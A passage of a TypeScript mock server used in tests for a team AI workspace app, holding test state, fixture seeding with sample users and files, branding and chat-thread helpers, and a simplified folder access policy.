    return { hosted: false, active: false, canGoBack: true, stale: false, by: null as { id: string; name: string } | null, at: null as string | null, people: null as number | null, shared: null as number | null }
  }
  /** a share sign-in under way: its flow id, and which share it signs in again for */
  driveShareFlow: { id: string; shareId: string | null; polls: number } | null = null
  /** Admin > AI connections: the team's connections (secrets are opened with the real server sealing code and dropped) */
  credentials: Credential[] = []
  credMemberOwn = true
  credSharedSubscriptions = false
  credLogins = new Map<string, Omit<CredentialLogin, 'personal'> & { userId: string; personal: boolean; label: string; reconnectId?: string }>()
  sealer = new Sealer(fs.mkdtempSync(path.join(os.tmpdir(), 'mycel-mock-seal-')))
  /** External services (like server/src/integrations): personal and team connections. Keys and tokens are kept apart
   * and never go back out (only `hasSecret`). */
  integrations: MockIntegration[] = []
  /** programs on the team server (like integrations/connections/stdio-srt.ts): whether each runs now and its error log
   * while it needs a look; `programsReady`: this server runs programs (POST /__test/program {ready: true}; off until a
   * test turns it on, so Settings' Add custom connector stays as before for every other spec) */
  programs = new Map<string, { running: boolean; log: string | null }>()
  programsReady = false
  plugins = new MockPlugins()
  /** Gmail, Google Calendar, Google Docs, Google Sheets (test/mock/googleApps.ts): nothing set up until a test does */
  googleApps = new MockGoogleApps()
  /** whom the account shared with the team includes, and how many active people (googleApps.ts) */
  readonly googleAppsWired = (() => {
    this.googleApps.covers = (access, userId) => { const u = this.users.find((x) => x.id === userId); return !!u && this.templateCovers({ access }, u) }
    this.googleApps.countOf = (access) => this.users.filter((u) => u.status === 'active' && this.templateCovers({ access }, u)).length
  })()
  /** after-update to-dos an admin dismissed (server/src/system/after-update.ts) */
  afterDismissed: string[] = []
  integrationSecrets = new Map<string, string>()
  integrationFlows = new Map<string, { flow: IntegrationFlow; integrationId: string; userId: string; polls: number }>()
  /** an admin's requests to members to connect a service as their own (like server/src/integrations/connections/requests.ts) */
  integrationRequests: (IntegrationRequest & { integrationId: string | null })[] = []
  /** an admin's templates each member connects with their own key (like server/src/integrations/connections/templates.ts) */
  integrationTemplates: (Omit<IntegrationTemplate, 'connected'> & { version: number })[] = []
  /** Team AX Cloud (server/src/system/deployment.ts): /__test/cloud switches it on until the next reset */
  cloud = false
  /** "Ask people to clean up" pressed (until the next reset) */
  cleanupAskedAt: string | null = null
  /** the 7-day team goal Home shows owners and admins (onboarding G): none unless /__test/team-goal sets one */
  teamGoal: TeamGoal | null = null
  /** Home's frequent skills (GET /api/skills/popular): none unless /__test/popular-skills names some by path */
  popular: { path: string; uses: number; users: number }[] = []
  /** Home's "what my group often asks" (GET /api/questions/often-asked): none unless /__test/often-asked sets the
   * team's list (`team`) or a group's (`groups`: group id → its sentences); like the server, a list under 3 items does
   * not show, a group's only to its members, the team's when none of the caller's groups has one, nothing while the
   * team setting is off */
  oftenAsked: { team: string[]; groups: Record<string, string[]> } = { team: [], groups: {} }
  /** POST /__test/dev-env: the dev environment (experiment) is on until the next reset (Me.server.devEnv, Team settings
   * › Dev environment, warning version 2, the queue of the chat's runs); otherwise its endpoints answer 404, like a
   * server without MYCEL_DEV_ENV */
  devEnv: { srt?: { running: DevEnvRun[]; waiting: DevEnvRun[] } } | null = null
  /** POST /__test/html-pdf: the server prints HTML to PDF ("PDF로 저장" in an .html preview); the pages printed, with how */
  htmlPdf = false
  htmlPdfCalls: { path: string; how: 'save' | 'download' }[] = []
  /** the team's CLI tools (shared/src/api/team-cli.ts): none, and the server runs them, until a test says otherwise
   * (POST /__test/team-cli {unavailable?, tools?: [{id, state?, version?, error?, access?, lastRun?}]}) */
  teamCli: { unavailable: import('@mycel/shared/api').TeamCliUnavailable | null; tools: import('@mycel/shared/api').TeamCliAdminTool[] } = { unavailable: null, tools: [] }
  static teamCliCatalog = [
    { id: 'gh' as const, name: 'GitHub CLI', vendor: 'GitHub', version: '2.83.2', plainFields: [] as string[] },
    { id: 'wrangler' as const, name: 'Cloudflare Wrangler', vendor: 'Cloudflare', version: '4.54.0', plainFields: ['CLOUDFLARE_ACCOUNT_ID'] },
    { id: 'supabase' as const, name: 'Supabase CLI', vendor: 'Supabase', version: '2.65.5', plainFields: [] as string[] },
    { id: 'vercel' as const, name: 'Vercel CLI', vendor: 'Vercel', version: '68.9.0', plainFields: [] as string[] },
  ]
  teamCliTool(id: string, by: { id: string; name: string } | null, o: Partial<import('@mycel/shared/api').TeamCliAdminTool> = {}): import('@mycel/shared/api').TeamCliAdminTool {
    const c = MockServer.teamCliCatalog.find((x) => x.id === id)
    if (!c) fail('validation', 400)
    return { id: c!.id, name: c!.name, vendor: c!.vendor, state: 'ready', version: c!.version, catalogVersion: c!.version, sizeBytes: 40_000_000, error: null, access: { everyone: true, groups: [], users: [] },
      addedBy: by, addedAt: now(), plain: {}, lastRun: null, addCheck: null, ...o }
  }
  teamCliOf(id: string) {
    const x = this.teamCli.tools.find((t) => t.id === id)
    if (!x) fail('not_found', 404)
    return x!
  }
  /** the team setting devEnv.team (GET and PUT /api/admin/dev-env), off until an admin turns it on */
  devEnvTeam = MockServer.devEnvTeamDefault()
  static devEnvTeamDefault() {
    return { extraDomains: [] as string[], enabled: false, scope: { mode: 'writers' as 'writers' | 'selected', groupIds: [] as string[], userIds: [] as string[] }, network: 'open' as 'open' | 'offline',
      limits: { cpus: 1, memoryMiB: 2560, pids: 512, diskGiB: 4, idleStopMin: 30 }, consent: null as { by: { id: string; name: string } | null; at: string; warningVersion: number } | null }
  }
  /** the sites a person allowed and her Full internet switch (GET /api/dev-env/sites); per person, like the server */
  devEnvSites = new Map<string, { sites: { host: string; createdAt: string }[]; full: boolean }>()
  /** POST /__test/dev-env {fullTeamOff: true}: the team's "allow all sites" policy is off until the next reset */
  devEnvFullTeamOff = false
  devEnvSitesOf(userId: string) {
    if (!this.devEnv?.srt) fail('not_found', 404)
    const mine = this.devEnvSites.get(userId) ?? { sites: [], full: false }
    this.devEnvSites.set(userId, mine)
    const base = { fullAvailable: true, fullWarningVersion: 1, maxSites: 100 }
    if (this.devEnvTeam.network === 'offline') return { state: 'no_network' as const, sites: [], fullInternet: false, teamSites: [], ...base }
    return { state: 'on' as const, sites: mine.sites, fullInternet: mine.full && !this.devEnvFullTeamOff, fullTeamOff: this.devEnvFullTeamOff, teamSites: ['registry.npmjs.org', 'pypi.org', 'github.com', ...this.devEnvTeam.extraDomains], ...base }
  }
  devEnvTeamView() {
    if (!this.devEnv) fail('not_found', 404)
    return { setting: this.devEnvTeam, defaultDomains: ['registry.npmjs.org', 'pypi.org', 'github.com'], plan: { plan: 'starter', maxRunning: 1, cpus: 2, memoryMiB: 3072, pids: 1024, network: 'open' },
      warningVersion: 2, availability: { available: true } }
  }

  constructor(o: { setup?: boolean } = {}) {
    this.reset(o)
  }

  generation = 0
  /** "busy-once" sends already turned away once (sendMessage: an answer started in another window a moment before) */
  busyOnce = new Set<string>()

  /** seeded people (olga, bob) have no language of their own */
  usersFollowTeam = false

  /** POST /__test/upload-delay: the bytes of an upload are in, the answer takes this long (a server that is finishing) */
  uploadDelayMs = 0
  private uploadAnswer = () => new Promise<void>((done) => setTimeout(done, this.uploadDelayMs))
  /** 팀 파일's AI picks (server/src/onboarding/file-rank.ts, short): by words in the names; POST /__test/file-rank
   * {ai: 'none' | 'failed' | 'timeout', delayMs} answers otherwise until the next reset; GET /__test/file-rank lists
   * the entries each pick was sent (names and metadata only) */
  fileRank: { ai: 'done' | 'none' | 'failed' | 'timeout'; delayMs: number } = { ai: 'done', delayMs: 0 }
  /** the website's pictures the reading kept (server/src/onboarding/brand-assets.ts) and its logo picture, shown on
   * 회사 소개's company card (onboarding/brand-preview.ts); set by /__test/brand-photos */
  brandPhotos: Uint8Array<ArrayBuffer>[] = []
  brandLogoPicture: Uint8Array<ArrayBuffer> | null = null
  /** the website's square icon the reading staged (server/src/onboarding/site-icon.ts), set by /__test/site-icon */
  siteIcon: Uint8Array<ArrayBuffer> | null = null
  /** the team's AI helps (server/src/onboarding/site-icon-ai.ts, short): the press answers pending, and the staged icon
   * (the AI's pick) lands after `siteIconAiMs`; null: no AI (the rules alone, as before) */
  siteIconAiMs: number | null = null
  siteRun: { status: 'idle' } | { status: 'running' } | { status: 'set'; version: string; ai: 'checked' } | { status: 'none'; message: string } = { status: 'idle' }
  /** like server/src/integrations/connections/icon.ts: the service icon a custom connection gets when it is saved (the
   * mock's stand-in for the look at the service's website: POST /__test/connector-icon stages it), and the stored ones */
  connectorSiteIcon: Uint8Array<ArrayBuffer> | null = null
  integrationIcons = new Map<string, { bytes: Uint8Array<ArrayBuffer>; type: string; version: string } | null>()
  fileRankCalls: { entries: unknown[]; own?: boolean }[] = []
  /** the setup's folder plan (server/src/onboarding/files-organize.ts, short): `ai` as the AI would answer (done: the
   * name rules plus a project of the files whose names match `project.match`), each status call reads one more file */
  organize: { ai: 'done' | 'none' | 'failed' | 'timeout'; project: { name: string; match: string } | null } = { ai: 'done', project: null }
  organizeJobs = new Map<string, { userId: string; paths: string[]; read: number; total: number; plan: OrganizePlan | null; applied?: { moved: { from: string; to: string }[]; failed: string[] } }>()
  organizeCalls: { paths: string[] }[] = []
  /** the forms a draft was asked for (startFormSkillDraft) */
  formSkillCalls: string[] = []
  filesOrganized = false

  /** Admin › Team settings › File list (server/src/file-list/): POST /__test/file-list {status fields} sets what the
   * status says (a problem, the sign-in, counts); Run now runs at once and is done by the next status read */
  fileList: FileListStatus = mockFileList()
  /** the saved kit's fields, or the prefill (server/src/admin/brand.ts prefillKit) */
  brandFields(): BrandKitFields {
    if (this.brandKit) { const { version: _v, updatedAt: _u, ...f } = this.brandKit; return f }
    const colors = this.companyProfile?.colors ?? []
    const name = (this.companyProfile?.name?.trim() || this.settings.teamName).slice(0, 60)
    return { name, logo: this.teamIcon ? 'team-icon' : null, primary: colors[0] ?? BRAND_NEUTRAL, secondary: colors[1] ?? null, font: 'pretendard', footer: name.slice(0, 80), pageNumbers: true, confidential: false, theme: 'auto' }
  }
  /** GET /api/projects/:id/brand (routes/project-brand.ts): its members only, else 404 as for a missing project */
  projectBrandOf(id: string, u: User) {
    const p = this.projects.find((x) => x.id === id)
    if (!p || p.inTrash || !this.projectSees(p, u) || u.role === 'guest') return fail('not_found', 404)
    const editor = p.createdBy?.id === u.id || u.role === 'owner' || u.role === 'admin'
    const own = this.projectBrands.get(id) ?? null
    const logos = this.projectBrandLogos.get(id) ?? { live: null, pending: null }
    const team = this.brandKit ? this.brandAdmin() : null
    const teamFields = this.brandFields()
    const fields: BrandKitFields = own ? (({ version: _v, updatedAt: _u, ...f }) => f)(own) : { ...teamFields, logo: teamFields.logo === 'upload' ? (this.teamIcon ? 'team-icon' : null) : teamFields.logo }
    const lv = fields.logo === 'team-icon' ? this.teamIcon?.version : fields.logo === 'upload' ? logos.live?.version : null
    return {
      kit: { ...fields, version: own?.version ?? 0, updatedAt: own?.updatedAt ?? null, logoUrl: own && lv ? `/api/projects/${id}/brand/logo?v=${lv}` : null },
      saved: !!own, prefill: null,
      logos: { teamIcon: this.teamIcon?.version ?? null, upload: logos.live?.version ?? null, pending: editor ? logos.pending?.version ?? null : null },
      profileColors: (this.companyProfile?.colors ?? []).filter((c) => /^#[0-9a-f]{6}$/.test(c)),
      warnings: brandWarnings(fields), tokens: brandTokens(fields),
      own: !!own, canEdit: editor,
      team: team ? { kit: team.kit, tokens: team.tokens } : null,
    }
  }
  brandAdmin() {
    const f = this.brandFields()
    const logo = f.logo === 'team-icon' ? this.teamIcon : f.logo === 'upload' ? this.brandLogo : null
    const colors = this.companyProfile?.colors ?? []
    return {
      kit: { ...f, version: this.brandKit?.version ?? 0, updatedAt: this.brandKit?.updatedAt ?? null, logoUrl: logo ? `/api/brand/logo?v=${logo.version}` : null },
      saved: !!this.brandKit,
      tokens: brandTokens(f),
      prefill: this.brandKit ? null : { profileColors: colors.length > 0, teamIcon: !!this.teamIcon, teamName: !this.companyProfile?.name?.trim() },
      logos: { teamIcon: this.teamIcon?.version ?? null, upload: this.brandLogo?.version ?? null, pending: this.brandPending?.version ?? null },
      profileColors: colors,
      warnings: brandWarnings(f),
    }
  }
  reset(o: { setup?: boolean; teamLocale?: Locale; usersFollowTeam?: boolean; mustChange?: string; withAdmin?: boolean } = {}) {
    this.generation++
    this.widening = null
    this.forkUnnamed = new Set()
    this.chatWatcherIds = new Map()
    this.notReadyTold = new Set()
    this.chromeLinks = new Map()
    this.chromeCodes = []
    this.chromeAllProfiles = new Set()
    this.browserAsks = new Map()
    this.browserResumed = []
    this.fileList = mockFileList()
    this.presence = new Map()
    this.presenceSent = []
    this.typingSent = []
    this.statuses = new Map()
    this.statusClock = null
    this.uploadDelayMs = 0
    this.fileRank = { ai: 'done', delayMs: 0 }
    this.siteIcon = null
    this.siteIconAiMs = null
    this.brandPhotos = []
    this.brandLogoPicture = null
    this.siteRun = { status: 'idle' }
    this.connectorSiteIcon = null
    this.integrationIcons.clear()
    this.fileRankCalls = []
    this.moveRecent = new Map()
    this.moveDismissed = new Set()

    this.organize = { ai: 'done', project: null }
    this.organizeJobs = new Map()
    this.organizeCalls = []
    this.formSkillCalls = []
    this.filesOrganized = false
    this.setupNeeded = !!o.setup
    this.usersFollowTeam = !!o.usersFollowTeam
    this.serverVersion = '0.1.0'
    this.aiList = undefined
    this.cloud = false
    this.cleanupAskedAt = null
    this.teamGoal = null
    this.popular = []
    this.oftenAsked = { team: [], groups: {} }
    this.devEnv = null
    this.htmlPdf = false
    this.htmlPdfCalls = []
    this.devEnvTeam = MockServer.devEnvTeamDefault()
    this.teamCli = { unavailable: null, tools: [] }
    this.notifyPrefs = MockServer.notifyPrefsDefault()
    this.devEnvSites = new Map()
    this.devEnvFullTeamOff = false
    this.epoch = uuidv7()
    this.seq = 0
    this.buffer = []
    for (const ws of this.sockets) ws.close(1012, 'reset')
    this.sessions.clear()
    this.tempLogins.clear()
    this.passwords.clear()
    this.resets.clear()
    this.users = []
    this.groups = []
    this.invites = []
    this.handover = MockServer.handoverDefault()
    this.inbox = []
    this.serviceRequests = []
    this.teamLink = null
    this.revokedTeamLinks.clear()
    this.welcome = null
    this.memberWelcome = null
    this.memberWelcomeHidden = null
    this.organizeFilesRow = false
    this.companyProfile = null
    this.packExamples = {}
    this.packsFail = false
    this.preparedFail = false
    this.packInstallFails = 0
    this.shareHold = false
    this.profileDrafts = new Map()
    this.resultSuggestion = null
    this.closedSuggestions = new Set()
    this.skillDrafts = new Map()
    this.chats = []
    this.rooms = []
    this.roomMessages = new Map()
    this.sharedByClientId = new Map()
    this.answerRoomLinks = new Map()
    this.commentReads = new Map()
    this.shareEpoch = 0
    this.sources.clear()
    this.messages = []
    this.artifacts = []
    this.artifactDocs = []
    this.teamTemplates = []
    this.teamTemplateSamples = new Map()
    this.deckBuilds = []
    this.deckPaceMs = 40
    this.artifactEditMs = 1500
    this.deckThumbs = true
    this.deckTier = 'quick'
    this.allConfidential = false
    this.peopleChats.clear()
    this.nextArtifact = null
    this.projects = []
    this.projectMembers.clear()
    this.beforeUpdate = new Set()
    this.updateNoticeDismissed = new Set()
    this.trashedProjects.clear()
    this.trashMeta.clear()
    this.projectRowIds.clear()
    this.memories = []
    this.aiAllowances = []
    this.autoModes = new Map()
    this.autoRecent = []
    this.schedules = []
    this.scheduleRuns = new Map()
    this.scheduleRunMs = 200
    this.budgets = []
    this.versions = []
    this.aiCurrent = new Map()
    this.trash = []
    this.uploads.clear()
    this.attachments.clear()
    this.jobs.clear()
    this.resetLinks.clear()
    this.deletionRequests.clear()
    this.files.clear()
    this.log = []
    this.engineRequests = []
    this.suggestions = []
    this.skillVersionStore = new Map()
    this.skillChanges = []
    this.memberChoice = { mode: 'off', groupIds: [], userIds: [] }
    this.limitFallback = false
    this.codexEnabled = true
    this.codexSignedIn = false
    this.apiEngineEnabled = false
    this.driveClient = 'none'
    this.driveShares = []
    this.driveShareFlow = null
    this.googleOwn = MockServer.freshGoogleOwn()
    this.googleLogin = MockServer.freshGoogleLogin()
    this.credentials = []
    this.credMemberOwn = true
    this.credSharedSubscriptions = false
    this.credLogins.clear()
    this.busyOnce.clear()
    this.integrations = []
    this.programs.clear()
    this.programsReady = false
    this.plugins.reset()
    this.googleApps.reset()
    this.afterDismissed = []
    this.integrationSecrets.clear()
    this.integrationFlows.clear()
    this.integrationRequests = []
    this.integrationTemplates = []
    this.settings = defaultSettings()
    this.teamIcon = null
    this.brandKit = null
    this.brandLogo = null
    this.brandPending = null
    this.projectBrands.clear()
    this.projectBrandLogos.clear()
    this.speechKey = { set: false, hint: null, updatedAt: null }
    this.speechChosen = true
    this.pushGateway = { choice: 'default', url: null, defaultHost: 'push.trina.app', lockedBy: null }
    this.transcribeChats = []
    this.pieceLanguages = []
    this.pieceDropHint = false
    this.transcribeProgress = null
    this.speechHost = { cpuCores: 4, localPieceSec: 30, localSecPerSec: null, hosted: false, bigEnough: true, memoryGb: 16, localMissing: [] }
    if (o.teamLocale) this.settings.defaultLocale = o.teamLocale
    this.activeLeaf.clear()
    this.pendingAsk.clear()
    this.inCallAsks.clear()
    this.openAsks.clear()
    this.stopped.clear()
    this.queuePositions.clear()
    this.queueRevision = 0
    this.revoked.clear()
    this.restricted.clear()
    this.downloadOnly.clear()
    this.pluginManaged.clear()
    this.connection = defaultConnection()
    this.teamAddress = null
    this.guests.clear()
    this.guestCap = null
    this.hostSignIn = false
    this.answerTokens = { tokens: 80_000, from: 'default' }
    this.seatsFull = false
    this.slackOver = { admin: {}, mine: {} }
    this.lastRestore = null
    if (!this.setupNeeded) this.seed()
    // two admins besides the owner and Bob: Dana (signs in) and Eve (a row an admin cannot delete)
    if (o.withAdmin && !this.setupNeeded) {
      this.addUser({ id: 'dana', username: 'dana', name: 'Dana', role: 'admin', groupIds: [], localeChoice: this.usersFollowTeam ? null : 'ko' }, 'dana password 1')
      this.addUser({ id: 'eve', username: 'eve', name: 'Eve', role: 'admin', groupIds: [], localeChoice: this.usersFollowTeam ? null : 'ko' }, 'eve password 1')
    }
    for (const u of this.users) if (u.username === o.mustChange) u.mustChangePassword = true
  }

  seed() {
    const g: Group = { id: uuidv7(), name: '재무팀', description: '재무 자료', memberIds: ['olga'] }
    this.groups = [g]
    const own = this.usersFollowTeam ? null : 'ko'
    this.addUser({ id: 'olga', username: 'olga', name: 'Olga', role: 'owner', groupIds: [g.id], localeChoice: own }, OWNER_PASSWORD)
    this.addUser({ id: 'bob', username: 'bob', name: 'Bob', role: 'member', groupIds: [], localeChoice: own }, 'bob password 1')
    for (const p of ['docs', 'finance', 'finance/2026', 'marketing', 'secret', 'users', 'users/olga']) this.files.set(p, { type: 'folder', mtime: now() })
    this.putFile('marketing/plan.md', '# Plan\n\n- launch\n- grow\n')
    this.putFile('marketing/data.csv', 'name,value\nalpha,1\nbeta,2\n')
    this.putFile('marketing/notes.txt', 'hello notes')
    this.putFile('finance/2026/q3.csv', 'q,amount\nq3,100\n')
    this.putFile('marketing/page.html', '<h1>Hi</h1><script>document.body.append("ran")</script>')
    this.putFile('marketing/plan (충돌 사본 - Bob 2026-10-21 10.00).md', '# Plan conflicting\n')
    for (const [p, data] of officeFixtures()) this.putFile(p, data)
    for (const p of ['skills', 'skills/재무']) this.files.set(p, { type: 'folder', mtime: now() })
    this.putFile('skills/team-rules.md', '# 팀 규칙\n- 금액은 원 단위로 쓴다\n')
    this.folders = [
      { id: uuidv7(), path: 'finance', exists: true, createdAt: now(), rules: [] },
    ]
    this.folders[0]!.rules = [{ id: uuidv7(), folderId: this.folders[0]!.id, subjectType: 'group', subjectId: g.id, access: 'read', updatedBy: null, updatedAt: now() }]
    this.versions.push({ id: uuidv7(), path: 'marketing/plan.md', version: 1, sha256: 'a'.repeat(64), size: 20, author: { id: 'bob', name: 'Bob' }, turnId: null, kind: 'edit', conflictPath: null, createdAt: now(), savedBy: { id: 'olga', name: 'Olga' }, savedTurnId: null })
    this.versions.push({ id: uuidv7(), path: 'marketing/plan.md', version: 2, sha256: 'b'.repeat(64), size: 26, author: { id: 'olga', name: 'Olga' }, turnId: null, kind: 'edit', conflictPath: null, createdAt: now(), savedBy: { id: 'bob', name: 'Bob' }, savedTurnId: null })
    // a version identical to the file as it is now (after a restore): shown as "same as now", not offered
    this.versions.push({ id: uuidv7(), path: 'marketing/plan.md', version: 3, sha256: sha256Hex(this.files.get('marketing/plan.md')!.data!), size: 26, author: { id: 'olga', name: 'Olga' }, turnId: null, kind: 'restore', conflictPath: null, createdAt: now() })
    // finance is read-only for the owner here: versions can be downloaded, not restored
    this.versions.push({ id: uuidv7(), path: 'finance/2026/q3.csv', version: 1, sha256: 'c'.repeat(64), size: 12, author: { id: 'olga', name: 'Olga' }, turnId: null, kind: 'edit', conflictPath: null, createdAt: now() })
  }

  /** like the server: people without their own language see the team default */
  syncLocales() {
    for (const u of this.users) u.locale = u.localeChoice ?? this.settings.defaultLocale
  }

  addUser(u: Pick<User, 'id' | 'username' | 'name' | 'role' | 'groupIds'> & { mustChangePassword?: boolean; localeChoice?: Locale | null; email?: string | null }, password: string) {
    const user: User = { email: null, status: 'active', mustChangePassword: false, locale: 'ko', localeChoice: null, createdAt: now(), lastSeenAt: null, ...u }
    user.locale = user.localeChoice ?? this.settings.defaultLocale
    this.users.push(user)
    this.passwords.set(user.username, password)
    return user
  }

  /** "name (2).ext", "name (3).ext", …: the first one not taken (onExists rename) */
  freePath(p: string): string {
    for (let i = 2; ; i++) {
      const q = p.replace(/(\.[^./]+)?$/, (ext: string) => ` (${i})${ext}`)
      if (!this.files.has(q)) return q
    }
  }

  putFile(path: string, content: string | Uint8Array) {
    const data = typeof content === 'string' ? enc.encode(content) : content
    this.files.set(path, { type: 'file', data, mtime: now() })
  }

  // ---------------- access (simplified policy) ----------------
  /** folders taken away from everyone by POST /__test/revoke (an admin's rule change) */
  revoked = new Set<string>()
  /** POST /__test/restrict {path, users}: a folder only those people may open (a project's participants) */
  restricted = new Map<string, string[]>()
  /** answers' "참고한 파일" as recorded (GET .../messages/:messageId/sources checks each against the viewer now) */
  sources = new Map<string, MessageSourceFile[]>()
  // ---------------- threads on AI answers in shared chats (server/src/chat/threads.ts, short) ----------------
  /** the replies under answers, oldest first; who follows each thread (the asker, the repliers) and the newest they read */
  chatThreadReplies: { id: string; chatId: string; rootId: string; authorId: string; content: string; clientId: string; createdAt: string; mentions?: string[] }[] = []
  chatThreadFollows = new Map<string, Map<string, string | null>>()
  /** the answer a thread is under: a finished answer of a chat shared now (the mock's Chat.shared); else 404 */
  threadRoot(chatId: string, rootId: string) {
    const chat = this.chats.find((x) => x.id === chatId) ?? fail('not_found', 404)
    const m = this.messages.find((x) => x.id === rootId && x.chatId === chatId && x.role === 'assistant')
    if (!m || !chat.shared || (m.status !== 'done' && m.status !== 'stopped')) fail('not_found', 404)
    return { chat, m: m! }
  }
  threadSummary(rootId: string, viewer: string) {
    const list = this.chatThreadReplies.filter((r) => r.rootId === rootId)
    if (!list.length) return null
    const repliers: { id: string; name: string }[] = []
    for (const r of [...list].reverse()) if (!repliers.some((x) => x.id === r.authorId) && repliers.length < 3) repliers.push({ id: r.authorId, name: this.users.find((u) => u.id === r.authorId)?.name ?? r.authorId })
    const read = this.chatThreadFollows.get(rootId)
    const newReplies = !!read?.has(viewer) && list.some((r) => r.authorId !== viewer && r.id > (read.get(viewer) ?? ''))
    return { replyCount: list.length, lastReplyAt: list.at(-1)!.createdAt, repliers, newReplies }
  }
  threadReplyOut(r: { id: string; chatId: string; rootId: string; authorId: string; content: string; createdAt: string; mentions?: string[] }, viewer: string) {
    const u = this.users.find((x) => x.id === r.authorId)
    const chat = this.chats.find((x) => x.id === r.chatId)
    return { id: r.id, chatId: r.chatId, rootId: r.rootId, author: u ? { id: u.id, name: u.name } : null, content: r.content, mentions: r.mentions ?? [], createdAt: r.createdAt, canDelete: r.authorId === viewer || chat?.shared?.by.id === viewer }
  }
  /** who a thread's box may mention (ChatThreadPage.people, chat/threads.ts threadPeople): the mock's active members
   * other than the viewer (no guests: the mock's shared chats are members' chats), by name */
  threadPeople(viewer: string) {
    return this.users.filter((u) => u.status === 'active' && u.role !== 'guest' && u.id !== viewer).map((u) => ({ id: u.id, name: u.name })).sort((a, b) => a.name.localeCompare(b.name))
  }
  // ---------------- people messages of a shared chat (server/src/chat/people-messages.ts, short) ----------------
  // docs/decisions/20261210-shared-chat-group-chat.md: people talk to each other in a shared chat (no turn); a quote
  // (답장) of a message of the chat; "@" mentions of who sees it (the mock: its active members and guests); my notice
  // level. Every window of the mock hears every chat.people event. No read count (as the server).
  peopleMsgs: { id: string; chatId: string; authorId: string; content: string; mentions: string[]; replyTo?: { kind: 'message' | 'people'; id: string }; clientId: string; createdAt: string; editedAt: string | null; deleted?: true; attachments?: Attachment[]; answerId?: string | null; mentionsAll?: true }[] = []
  /** chatId/userId/answer ('' the chat's own) → when that person read those comments to (POST …/comments/read) */
  commentReads = new Map<string, string>()
  notifyLevels = new Map<string, 'all' | 'mentions' | 'off'>()
  /** the work card's "who has it open now" (GET /api/chats/:id/viewers): set by POST /__test/chat-viewers {chatId, ids};
   * the route lists only those who see the chat, never the caller (server chat/people-messages.ts chatWatchers) */
  chatWatcherIds = new Map<string, string[]>()
  /** a message's quote as the viewer sees it now (shared ReplyQuote) */
  quoteOf(chatId: string, ref: { kind: 'message' | 'people'; id: string }): ReplyQuote | null {
    const cut = (t: string) => (t.length > 200 ? `${t.slice(0, 200)}…` : t)
    if (ref.kind === 'people') {
      const p = this.peopleMsgs.find((x) => x.id === ref.id && x.chatId === chatId)
      if (!p) return null
      const u = this.users.find((x) => x.id === p.authorId)
      const files = !p.deleted && !p.content.trim() && p.attachments?.length ? { n: p.attachments.length, photos: p.attachments.every((a) => a.kind === 'image') } : undefined
      return { kind: 'people' as const, id: p.id, author: u ? { id: u.id, name: u.name } : null, text: p.deleted ? '' : cut(p.content), ...(p.deleted ? { deleted: true as const } : {}), ...(files ? { files } : {}) }
    }
    const m = this.messages.find((x) => x.id === ref.id && x.chatId === chatId)
    if (!m) return null
    if (m.role === 'assistant') return { kind: 'message' as const, id: m.id, author: null, ai: true as const, text: cut(m.content) }
    return { kind: 'message' as const, id: m.id, author: m.author ?? null, text: cut(m.content) }
  }
  /** a chat shared now, and who shared it (the shared layers' maps, or POST /__test/people-chat's mark) */
  sharerOf(chatId: string): string | null {
    return this.sharedChats.get(chatId)?.by.id ?? this.chats.find((x) => x.id === chatId)?.shared?.by.id ?? null
  }
  /** who "@" may mention in a shared chat, never me: a chat shared with people, its people (peopleAudience); else the
   * mock's active members (not "outsider") */
  mentionPeople(viewer: string, chatId?: string) {
    const ppl = chatId && this.peopleShared.has(chatId) ? new Set(this.peopleAudience(chatId)) : null
    return this.users.filter((u) => u.status === 'active' && u.id !== viewer && u.username !== 'outsider' && (!ppl || ppl.has(u.id))).map((u) => ({ id: u.id, name: u.name })).sort((a, b) => a.name.localeCompare(b.name))
  }
  peopleOut(p: MockServer['peopleMsgs'][number], viewer: string) {
    const u = this.users.find((x) => x.id === p.authorId)
    const mine = p.authorId === viewer
    if (p.deleted) return { id: p.id, chatId: p.chatId, author: u ? { id: u.id, name: u.name } : null, content: '', mentions: [], createdAt: p.createdAt, editedAt: p.editedAt, deleted: true as const, canEdit: false, canDelete: false, answerId: p.answerId ?? null }
    const quote = p.replyTo ? this.quoteOf(p.chatId, p.replyTo) : null
    return { id: p.id, chatId: p.chatId, author: u ? { id: u.id, name: u.name } : null, content: p.content, mentions: p.mentions, ...(quote ? { replyTo: quote } : {}), ...(p.attachments?.length ? { attachments: p.attachments } : {}), ...(p.mentionsAll ? { mentionsAll: true as const } : {}), createdAt: p.createdAt, editedAt: p.editedAt, canEdit: mine, canDelete: mine || this.sharerOf(p.chatId) === viewer, answerId: p.answerId ?? null }
  }
  /** the comments under an answer as `viewer` sees them (server people-messages.ts commentSummaries) */
  commentSummary(chatId: string, answerId: string, viewer: string) {
    const list = this.peopleMsgs.filter((p) => p.chatId === chatId && (p.answerId ?? null) === answerId && !p.deleted)
    if (!list.length) return undefined
    const read = this.commentReads.get(`${chatId}/${viewer}/${answerId}`) ?? ''
    const people = [...new Map([...list].reverse().map((p) => [p.authorId, p])).values()].slice(0, 3).map((p) => this.users.find((u) => u.id === p.authorId)).filter(Boolean).map((u) => ({ id: u!.id, name: u!.name }))
    return { count: list.length, unread: list.filter((p) => p.authorId !== viewer && p.createdAt > read).length, people }
  }
  /** POST /__test/confidential {all: true}: Safe operations 1A is on (Me.server.allChatsConfidential) */
  allConfidential = false
  /** POST /__test/people-chat {chatId}: chats shared with people and groups (Chat.shared.kind people); a file from the
   * computer there is kept with the chat (server/src/chat/chat-files.ts: Attachment source 'chat', no team path) */
  peopleChats = new Set<string>()
  /** POST /__test/artifact: what the next "artifact" answer writes */
  nextArtifact: { type: 'html' | 'svg' | 'react' | 'mermaid'; content: string } | null = null
  /** a trash item the person sees and may restore (server trashVisible): write access to its original path, and never
   * in another person's users/<id> (the mock's access() lets the owner write there; the server's trash does not) */
  trashRestorable(path: string, user: User): boolean {
    const s = path.split('/')
    if (s[0] === 'users' && s.length >= 2 && s[1] !== user.id) return false
    return this.access(path, user) === 'write'
  }
  access(path: string, user: User): 'none' | 'read' | 'write' {
    if (path === '' ) return 'write'
    if ([...this.revoked].some((r) => path === r || path.startsWith(r + '/'))) return 'none'
    if ([...this.restricted].some(([r, ids]) => (path === r || path.startsWith(r + '/')) && !ids.includes(user.id))) return 'none'
    if (path === 'secret' || path.startsWith('secret/')) return 'none'
    if (path.startsWith('users/')) {
      const owner = path.split('/')[1]
      return owner === user.id || user.role === 'owner' ? 'write' : 'none'
    }
    // a guest reads only inside the project they are in (the folder rules of their project, below)
    if (user.role === 'guest' && !path.startsWith('projects/')) return 'none'
